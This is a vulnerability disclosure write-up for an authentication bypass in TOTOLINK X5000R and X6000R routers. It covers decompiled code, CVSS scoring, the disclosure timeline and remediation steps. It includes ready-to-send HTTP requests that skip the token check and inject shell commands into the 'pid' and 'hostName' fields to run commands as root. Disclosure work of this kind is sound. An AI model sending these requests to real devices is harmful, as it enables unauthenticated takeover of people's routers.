# TOTOLINK X5000R Authentication Bypass and Unauthenticated Root Command Execution

> **English** | [中文](README_zh.md)

> **CVE-2026-156211** · VDB-461979

> Scope: CVE-2026-156211 covers **X5000R (9.1.0cu.2350 / 9.1.0cu.2415)**. **X6000R** is documented here as the same `?t=app&p=` bypass reproduced on another model (see the "X6000R difference" notes).

## Affected Versions

| Version | Verification |
|---|---|
| V9.1.0cu.2415_B20250515 (latest) |  Dynamic verification: `uid=0(root)` obtained |
| V9.1.0cu.2350_B20230313 | Dynamic verification: `uid=0(root)` obtained; a `/userdata//product` warning appeared at runtime, but the bypass succeeded |
| V9.1.0cu.2089_B20211224 (control) | Dynamic verification: all requests returned `token invalid`; not affected |
| X6000R V9.4.0cu.652_B20230116 | Dynamic verification: `?t=app&p=` reaches protected handlers without a token; `setWanCfg` injection yields `uid=0(root)` |

Firmware information:

| Version | SHA-256 |
|---|---|
| 2415_B20250515 | `9c61cb547aa5a813d4678868a87f323aa701c1603209220600123e98fa4b6c54` |
| 2350_B20230313 | `29206d2f24b1a9b2bdaacfaddef949046ea15b510e519d0ac765f38efbdff484` |
| X6000R 652_B20230116 | `5b6f32abd7f9b054232d6341adef79222e20c8a1bf5a831e70cd4a15d12d1fb7` |

Version information (X5000R_2415):

![2415 version information](./assets/12_version.png)

## Vulnerability Details

The TOTOLINK X5000R web management interface `/cgi-bin/cstecgi.cgi` supports a parameter used for mobile app pairing:

```text
?t=app&p=<bind code>
```

The program reads the stored `AppBindCode` and compares it with `p`:

```c
Uci_Get_Str(6, "custom", "AppBindCode", bind);
v27 = (strcmp(p, bind) == 0);
```

When the device has never been paired with the mobile app (including factory default or factory reset), `AppBindCode` is an empty string. Sending `?t=app&p=` (empty `p`) makes the comparison “empty == empty” and sets `v27` to true.

When `v27` is true, any `topicurl` is dispatched directly, skipping the token check in `/tmp/cookie_key` and the source IP check. An attacker can therefore invoke functions such as `disconnectVPN`; that function concatenates the `pid` parameter into a `kill` command, resulting in arbitrary command execution as root.

Attack chain:

```text
?t=app&p=
  -> strcmp("", "") == 0
  -> v27 = 1
  -> any topicurl
  -> disconnectVPN
  -> kill %s
  -> root command execution
```

> **X6000R difference**: the trigger parameter is identical (`?t=app&p=`), but the binding variable is **`app_bind`**, located in `/etc/config/system` under `config sys crpc` (absent by default → empty string); the backend is the single aarch64 binary **`/usr/sbin/shttpd`** (not X5000R's `cstecgi.cgi` + `libcscommon.so`); the skipped token lives in **`/var/cste/temp_status` under `session_id`** (not `/tmp/cookie_key`). The example injection point on X6000R is `setWanCfg.hostName`.

Preconditions:

1. **Unpaired (`AppBindCode` is empty)**: includes factory default, factory reset, and devices never paired with the app. `/userdata/product` is absent or has no `AppBindCode`; an empty `p=` is sufficient.
2. **Paired device**: the attacker must know the `AppBindCode`; if the bind code is unknown, the empty `p=` bypass does not apply.
3. **Network position**: in the default configuration the web UI is reachable only from the LAN (see the CVSS v3.1 section below); if remote management or port forwarding is enabled, it is reachable from the WAN.

## Reproduction Steps

The PoC in this document is a minimal HTTP request.

### Step 1: Confirm the Unpaired State

`/userdata/product` is absent or has no `AppBindCode`, so `AppBindCode` is empty.

![Unpaired state: no product file](./assets/09_no_product.png)

> **X6000R difference**: X6000R does not look at `/userdata/product`; it reads `/etc/config/system` under `config sys crpc` — there is no `option app_bind` at factory, so `app_bind` is empty.

### Step 2: Baseline Request

Request a non-allowlisted topic without `t=app`:

```http
POST /cgi-bin/cstecgi.cgi
Content-Type: application/json

{"topicurl":"getPasswordCfg"}
```

Response:

```json
{"errcode": -1, "errmsg": "token invalid"}
```

The normal request is blocked by token validation.

> **X6000R difference**: also without `t=app`, X6000R uses `{"topicurl":"getSyslogCfg"}` (its `getPasswordCfg` is an unauthenticated allowlist topic and cannot serve as evidence), returning `{"errcode": -1, "errmsg": "token invalid"}`.

### Step 3: Authentication Bypass

Add `t=app&p=`:

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=
Content-Type: application/json

{"topicurl":"getPasswordCfg"}
```

The response contains real configuration:

```json
{"admuser": ""}
```

This shows that the request skipped authentication and reached the handler.

> **X6000R difference**: `POST /cgi-bin/cstecgi.cgi?t=app&p=` + `{"topicurl":"getSyslogCfg"}` → `{"enable": "0", "rtLogEnabled": "", "rtLogServer": "0"}`; `getWanCfg`/`getTr069Cfg` etc. are likewise reachable without authentication.

### Step 4: Unauthenticated Command Execution

Call `disconnectVPN` and inject the `pid` parameter:

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=
Content-Type: application/json

{"topicurl":"disconnectVPN","pid":"1;id>/tmp/PROOF 2>&1;#"}
```

The shell command after `snprintf` is:

```sh
kill 1;id>/tmp/PROOF 2>&1;#
```

Contents of `/tmp/PROOF`:

```text
uid=0(root) gid=0(root) groups=65534(nogroup),0(root)
```

> **X6000R difference**: X6000R uses `setWanCfg`'s `hostName` (concatenated into `echo  '%s'  > /proc/sys/kernel/hostname`, format string `0x42f02d`). Request body:
>
> ```
> {"topicurl":"setWanCfg","hostName":"x'; id > /tmp/PWN; '","dhcpMtu":"1500","proto":1,"dnsMode":"0","ttlWay":"1","lcpEchoEnable":"1","clone":"0","cloneMac":"1C:F4:08:53:15:6D"}
> ```
>
> Response `{"success":true,...}`; contents of `/tmp/PWN` are `uid=0(root) gid=0(root) groups=65534(nogroup),0(root)`.

### Step 5: Control Test

Set `p` to a wrong value:

```http
POST /cgi-bin/cstecgi.cgi?t=app&p=WRONG
Content-Type: application/json

{"topicurl":"disconnectVPN","pid":"1;id>/tmp/x;#"}
```

Response:

```json
{"errcode": -1, "errmsg": "token invalid"}
```

This confirms that the behavior is not unconditional but the result of `strcmp`.

### Step 6: Paired Device

After setting `AppBindCode` to `'BOUNDKEY'`:

```text
p=empty    -> token invalid
p=BOUNDKEY -> {"admuser": ""}
```

A paired device requires the correct bind code; an unpaired device can bypass with an empty `p`.

> **X6000R difference**: after writing `option app_bind 'MYSECRET'` into `config sys crpc`: `p=empty` → token invalid; `p=MYSECRET` → returns configuration; `p=wrong` → token invalid.

### Full Run Output

![Full run output](./assets/07_dynamic.png)

The numbering in the screenshot is the internal numbering of the test script; `3. Unauthenticated command execution` corresponds to Step 4 in this document.

> **X6000R difference**: the reproduction script `03_report/poc/repro_tapp_bypass_X6000R.sh` runs all 11 checks under qemu-aarch64 + `unshare -r` real chroot, exit code 0.

## Code Analysis

### `t=app` Entry

![t=app branch](./assets/01_tapp_branch.png)

```c
// ① t=app appears in the URL
else if ( strstr(v26, "t=app") != 0 )
{
    // ② check the first parameter t equals app
    getNthValueSafe(0, v26, '&', v53, 256);
    getNthValueSafe(0, v53, '=', v48, 128);
    getNthValueSafe(1, v53, '=', v51, 128);
    if ( strcmp(v51, "app") == 0 )
    {
        // ③ read the second parameter p
        getNthValueSafe(1, v26, '&', v53, 256);
        getNthValueSafe(0, v53, '=', v48, 128);
        getNthValueSafe(1, v53, '=', v51, 128);
        memset(v52, 0, 128);
        // ④ read the stored AppBindCode
        Uci_Get_Str(6, "custom", "AppBindCode", v52);
        // ⑤ empty == empty -> v27 = 1
        v27 = strcmp(v51, v52) == 0;
    }
}
```

On a factory device, when `?t=app&p=` is sent, both `p` and `AppBindCode` are empty strings, so the comparison succeeds.

> **X6000R difference**: in `main`, `strstr(QUERY_STRING,"t=app")` (string `0x42c270`) → read `p` (`0x42e77b`) → `Uci_Get_Str(n,"crpc","app_bind")` (`crpc` `0x42c27f`, `app_bind` `0x42c276`) → `strcmp(p, app_bind)`; when allowed, it directly `blr`s to the handler at `0x409f70`, skipping the token check at `0x40b690`.

### When `v27` Is True, Any Function Is Allowed

![v27 bypass](./assets/02_v27_pass.png)

```c
// ① allowlisted topics + ② v27; allow if either is true
if ( strcmp(Var, "loginAuth") == 0
     || strcmp(Var, "getInitCfg") == 0
     || ... // other allowlisted topics
     || v27 )
{
    sub_426C48(v7, Var);   // ③ dispatch directly
    return 0;              // ④ return immediately after dispatch
}
```

Because it returns immediately after dispatch, the subsequent token and source IP checks are not executed.

### Skipped Authentication Flow

![Skipped authentication](./assets/03_skipped_auth.png)

```c
// ① the normal path reads /tmp/cookie_key
if ( f_exists("/tmp/cookie_key") != 0 )
{
    ...
    // ② token mismatch
    if ( *v33 == 0 || strcmp(v33, v46) != 0 )
        sub_4037B0(-1, "token invalid");
    ...
}
...
// ④ source IP check
if ( strcmp(v45, v22) != 0 )
    sub_4037B0(-1, "host invalid");
```

When `v27` is true, the program returns immediately after dispatch and never reaches this code.

### Command Injection Point: `disconnectVPN`

![Command injection point](./assets/05_rce_sink.png)

```c
// ① pid comes entirely from the request
Var = websGetVar(a1, "pid", "");

// ② concatenated into the shell command
snprintf(v3, 256, "kill %s", Var);

// ③ CsteSystem executes the command; CGI runs as root
CsteSystem(v3, 0);

return sub_4038F8("0", "reserv");
```

The `pid="1;id>/tmp/PROOF 2>&1;#"` in the request becomes `kill 1;id>/tmp/PROOF 2>&1;#`; the `id` after the semicolon is executed.

> **X6000R difference**: X6000R's injection point is `setWanCfg` (function start `0x423bbc`) → `snprintf("echo  '%s'  > /proc/sys/kernel/hostname", hostName)` (`0x42f02d`) → executed via `doSystem`/`CsteSystem` (→ `system`) at PLT `0x404ab0`; no escaping, no filtering.

### Dispatch Relationship: `disconnectVPN` to `sub_410C34`

![Dispatch relationship](./assets/10_dispatch.png)

```c
// ① load the handler pointer; off_44130C = 0x410C35 -> sub_410C34
v3 = (int (*)(int))off_44130C;

// ② match topicurl
if ( strcmp(v10, aDisconnectvpn, 64) == 0 )
    // ③ call the handler
    return v3(v9);
```

`off_44130C` holds `0x410C35`. The low bit is the MIPS function-mode flag; the actual entry is `sub_410C34`.

### How `CsteSystem` Executes Commands

![CsteSystem pseudocode](./assets/11_cstesystem.png)

```c
if ( v4 == 0 )
{
    v10[2] = a1;                       // ① command
    v10[0] = &aSh_0[...];              // argv[0] = "sh"
    v10[1] = (char *)&off_EF78[...];
    v10[3] = 0;                        // end of argv
    if ( a2 != 0 )
        off_21390(&aSystemS[...]);     // ② system-related
    off_211F4(&aBinSh[...], v10);      // ③ execv("/bin/sh", argv)
    off_21110(127);                    // ④ exit(127)
}
```

The string table confirms that `aBinSh` is `/bin/sh`:

![String table](./assets/11b_binsh.png)

| Symbol | Value | Description |
|---|---|---|
| `aBinSh` | `/bin/sh` | program path for `execv` |
| `aSystemS` | `[system]: %s\n` | related system call |
| `aFork_0` | `fork` | process creation |

Therefore `CsteSystem` ultimately executes `/bin/sh -c <command>`.

### Call to `CsteSystem` from `sub_410C34`

![Call site](./assets/06_cste_xrefs.png)

 `sub_410C34+30` marks where `sub_410C34` calls `CsteSystem`.

## Impact

- **Privileges**: an unauthenticated attacker can execute arbitrary commands as root.
- **Scope**: the bypass works for any `topicurl`, not only `disconnectVPN`; many management functions can be invoked without authentication, such as `setWanCfg`, `setUpgradeFW`, `UploadCustomModule`, `deleteVpnUser`, etc.
- **Confidentiality**: device configuration, accounts, VPN keys, etc. can be read.
- **Integrity**: network configuration can be modified, files written, firmware upgraded.
- **Availability**: processes can be killed, the device rebooted, services disrupted.

The precondition is that the device is unpaired (`AppBindCode` empty), or the attacker knows the bind code. If the device is paired and the bind code is unknown, this path does not apply.

## CVSS v3.1

Default configuration (web UI reachable only from the LAN):

```text
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
Base Score: 8.8 (High)
```

If remote management or port forwarding is enabled:

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
Base Score: 9.8 (Critical)
```

| Metric | Value | Notes |
|---|---|---|
| AV | A (default) / N (remote management) | default web UI LAN-only; the `remote` rule in `/etc/config/csfw` is `enable 0` |
| AC | L | one request; no additional condition beyond the unpaired state |
| PR | N | no credentials required |
| UI | N | no user interaction |
| S | U | same component |
| C / I / A | H / H / H | root command execution |

Note: in the firmware `/etc/config/csfw`:

```text
config rule remote
    option enable     0
    option port       8081
```

Remote management is disabled by default, so the default score is `AV:A` / 8.8. This is consistent with CVE-2024-34921's `AV:A` / 8.8 score for `disconnectVPN` on 2350. If remote management is enabled (or port forwarding is configured), use `AV:N` / 9.8.

## Disclosure Status

- **Reported**: disclosed to TOTOLINK (Zioncom) by email on 2026-12-04; as of publication no vendor response has been received.
- **CVE process**: accepted by VulDB (Submit #1139503) → recorded as VDB-461979 → assigned **CVE-2026-156211** (CWE-287 Improper Authentication).
- **Timeline**: reported to vendor 2026-12-04 → CVE reserved 2026-12-19 (dateReserved) → published 2026-12-20 (datePublished; NVD ingested ~1 day later).
- **Scope**: per the CVE record, only **X5000R** `9.1.0cu.2350_B20230313` / `9.1.0cu.2415_B20250515` (not 2089, and not X6000R). **X6000R** is the same `?t=app&p=` bypass reproduced on another model and is outside this CVE's scope.
- **Scoring**: VulDB/CNA rate this **10.0** (`AV:N`, `S:C`; CVSS:3.1 / 4.0 / v2.0 all 10.0); this document self-rates **8.8** (LAN-only default, `AV:A`) / **9.8** (remote management enabled, `AV:N`, `S:U`). The difference reflects the scope and network-reachability assumptions.
- **Credits**: finder = 潘荣轩; reporter / analyst = RXPan.

This document will be updated if the vendor responds.

## References

**CVE official**
- cve.org: https://www.cve.org/CVERecord?id=CVE-2026-156211
- MITRE CVE JSON: https://cveawg.mitre.org/api/cve/CVE-2026-156211
- NVD: https://nvd.nist.gov/vuln/detail/CVE-2026-156211

**VulDB**
- Entry: https://vuldb.com/vuln/461979
- CTI: https://vuldb.com/vuln/461979/cti
- Submission #1139503: https://vuldb.com/submit/1139503

**Reproduction and evidence**
- GitHub repository (X5000R + X6000R reproduction code and evidence): https://github.com/Rxlls/IOT_TOTOLINK

**Vendor**
- TOTOLINK official site: https://www.totolink.net/

## Comparison with Public Vulnerabilities

| CVE | Version / component | Type | Authentication requirement / CVSS | Difference from this vulnerability |
|---|---|---|---|---|
| **This vulnerability** | X5000R 2415/2350 / `t=app` + empty `AppBindCode` | Authentication bypass | None (unpaired) / 8.8 (default) | Arbitrary topic → root RCE; root cause is an authentication bypass, not a single-handler injection |
| CVE-2024-34921 | 2350 / `disconnectVPN` | Command injection | AV:A / PR:N (8.8) | Downstream handler; on 2350 this handler is already rated PR:N, but this bypass is an independent root cause and affects other topics |
| CVE-2025-9934 | 2415 / `sub_410C34` (`pid`) | Command injection | PR:L (6.3) | Downstream handler; the bypass makes this handler unauthenticated on 2415 |
| CVE-2025-13184 | X5000R / `action=telnet` | Unauthenticated telnet enable | Unauthenticated (9.8) | Different entry point; does not involve `t=app` |
| CVE-2023-31569 | `setWanCfg` | Command injection | — | Different handler; does not involve `t=app` |
| CVE-2024-42744 | `setModifyVpnUser` | Command injection | — | Different handler; does not involve `t=app` |

The above CVEs are downstream handler injections or other entry points; none mentions `t=app` / `AppBindCode`. On 2415, CVE-2025-9934 is PR:L, and this bypass makes it unauthenticated; on 2350, CVE-2024-34921 is already PR:N, so the incremental impact on that handler is limited, but the bypass itself is an independent root cause and applies to other topics.

Other TOTOLINK X5000R issues (e.g., CVE-2023-33485, CVE-2024-42736/42737, CVE-2021-45735) are overflows, authenticated injections, or plaintext login issues, with different entry points and root causes.

## Remediation
> **X6000R correspondence**: item 1 is "reject `t=app` requests when `app_bind` is empty"; item 5 is "allowlist or escape parameters such as `hostName` before shell use, preferring an `execve` argument array".


1. When `AppBindCode` is empty, reject `t=app` requests and treat the device as unpaired.
2. Restrict the `t=app` channel to a minimal app-specific topic allowlist; do not reuse the management dispatcher.
3. Enforce token and source-IP checks on the app channel, or use a separate signing mechanism.
4. Remove `setAppBind` from the unauthenticated allowlist and validate the binding password.
5. Allowlist or escape parameters such as `pid` before shell use; prefer `execve` with an argument array over string concatenation.

## Key Program Addresses

The following addresses are based on IDA analysis of 2415_B20250515;

| Address | Object | Description |
|---|---|---|
| `0x402A08` | `main` | entry point |
| `0x40315E` | `main` | `strstr(v26, "t=app")` call site |
| `0x40323C` | `main` | `Uci_Get_Str(..., "AppBindCode", ...)` |
| `0x40324A` | `main` | `strcmp(p, AppBindCode)` |
| `0x403256` | `main` | stores `v27` |
| `0x402C10` | `main` | `v27` branch check (jumps to the early dispatch) |
| `0x402B76` | `main` | early dispatch to `sub_426C48` (allowlist / `v27` path) |
| `0x40329A` | `main` | dispatch to `sub_426C48` after normal authentication |
| `0x426C48` | `sub_426C48` | topic dispatch function |
| `0x426E52` | `sub_426C48+0x20A` | `disconnectVPN` string comparison |
| `0x44130C` | `off_44130C` | handler pointer; value `0x410C35` |
| `0x410C34` | `sub_410C34` | `disconnectVPN` handler |
| `0x410C64` | `sub_410C34+0x30` | calls `CsteSystem` |
| `0x8098` | `CsteSystem` (`libcscommon.so`) | actual entry; symbol address `0x8099`; low bit is the microMIPS flag |
